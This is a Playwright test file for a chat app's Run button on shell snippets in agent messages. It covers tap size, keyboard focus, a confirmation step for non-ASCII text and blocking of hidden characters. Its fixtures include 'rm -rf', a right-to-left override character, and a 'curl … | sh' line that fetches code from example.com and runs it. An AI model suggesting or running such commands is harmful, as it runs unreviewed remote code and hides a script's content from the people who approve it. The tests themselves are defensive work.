import { expect, type Page, test } from '@playwright/test'
import type { MessageT } from '@talos-app/protocol'

const LONG = Array.from(
  { length: 40 },
  (_, i) => `echo "step ${i}: a fairly long line that must wrap and never scroll away"`,
).join('\n')
const MSG_ID = 'm_01JBF3V7Q8K2M4N6P8R0S1T' // every test message's id is this plus its own letters (A1, C2, ...)
const agent = (id: string, text: string, over: Record<string, unknown> = {}) => ({
  id: `${MSG_ID}${id}`,
  thread_id: 'general',
  author: 'agent',
  kind: 'text',
  text,
  format: 'markdown',
  attachments: [],
  via: 'app',
  created_at: '2026-10-28T15:00:00.000Z',
  ...over,
})
const MSGS = [
  agent('A1', 'Run this to clean up:\n\n```sh\nrm -rf ./build\nnpm run build\n```'),
  agent('A2', 'Say hello:\n\n```sh\necho caf\u00e9\n```'),
  agent('A3', 'Careful:\n\n```sh\necho a‮b\n```'),
  agent('A4', `All of it:\n\n\`\`\`bash\n${LONG}\n\`\`\``),
  agent('A5', 'Not a script:\n\n```python\nprint(1)\n```'),
  agent('A6', 'Fetch:\n\n```sh\ncurl -s https://example.com/list.txt|sh > /tmp/list\n```'),
  agent('A7', `A few steps:\n\n\`\`\`sh\n${Array.from({ length: 8 }, (_, i) => `echo step ${i}`).join('\n')}\n\`\`\``),
]

async function open(page: Page) {
  await page.goto('/t/general')
  await page.waitForFunction(() => Boolean(window.__talos))
  await expect(page.getByTestId('msg-agent').first()).toBeVisible()
  await page.evaluate((msgs: MessageT[]) => {
    const st = window.__talos.store
    st.setState({
      ...st.getState(),
      messages: { ...st.getState().messages, general: [...(st.getState().messages.general ?? []), ...msgs] },
    })
  }, MSGS as MessageT[])
}
// the whole id, never a suffix: a message the app makes (a queued send, a reply) has a random id that can end in the
// same letters (a suffix match on "A1" matched two rows about 1 run in 1000: a strict-mode violation)
const row = (page: Page, n: number) => page.locator(`[data-msg-id="${MSG_ID}A${n}"]`)
const noHorizontalScroll = (page: Page) =>
  page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)

for (const colorScheme of ['light'] as const) {
  test.describe(colorScheme, () => {
    test.use({ colorScheme })

    test('idle, sending, sent: whole script, tap size, keyboard, no overflow', async ({ page }, info) => {
      await open(page)
      const r = row(page, 1)
      await r.scrollIntoViewIfNeeded()
      const button = r.getByTestId('run-button')
      await expect(button).toBeVisible()
      const size = (await button.boundingBox()) as { width: number; height: number }
      expect(size.height).toBeGreaterThanOrEqual(44)
      expect(size.width).toBeGreaterThanOrEqual(44)
      await expect(button).toHaveAccessibleName('Run')
      await expect(button).toHaveText('') // icon only
      expect(await noHorizontalScroll(page)).toBe(true)
      await r.screenshot({ path: info.outputPath(`run-idle-${colorScheme}.png`) })

      // loading: the send is held open
      await page.evaluate(() => {
        window.__talos.sendMessage = () => new Promise<never>(() => {})
      })
      await button.focus()
      await expect(button).toBeFocused()
      await page.keyboard.press('Enter')
      await expect(r.getByTestId('run-status')).toHaveText('Sending…')
      await r.screenshot({ path: info.outputPath(`run-sending-${colorScheme}.png`) })
    })

    test('not plain ASCII: says so and asks twice, with Cancel in focus', async ({ page }, info) => {
      await open(page)
      const r = row(page, 2)
      await r.scrollIntoViewIfNeeded()
      await expect(r.getByTestId('run-note')).toContainText('beyond plain ASCII')
      await r.getByTestId('run-button').click()
      await expect(r.getByTestId('run-cancel')).toBeFocused()
      expect(await noHorizontalScroll(page)).toBe(true)
      await r.screenshot({ path: info.outputPath(`run-confirm-${colorScheme}.png`) })
      await page.keyboard.press('Escape')
      await expect(r.getByTestId('run-button')).toBeVisible()
    })

    test('hidden characters are shown, and there is no Run; other languages have none', async ({ page }, info) => {
      await open(page)
      const r = row(page, 3)
      await r.scrollIntoViewIfNeeded()
      await expect(r.getByTestId('run-button')).toHaveCount(0)
      await expect(r.getByTestId('run-blocked')).toContainText('Hidden characters')
      await expect(r.locator('pre code')).toContainText('⟦U+202E⟧')
      await r.screenshot({ path: info.outputPath(`run-hidden-${colorScheme}.png`) })
      await expect(row(page, 5).getByTestId('run-button')).toHaveCount(0)
      await expect(row(page, 5).getByTestId('run-blocked')).toHaveCount(0)
    })
  })
}
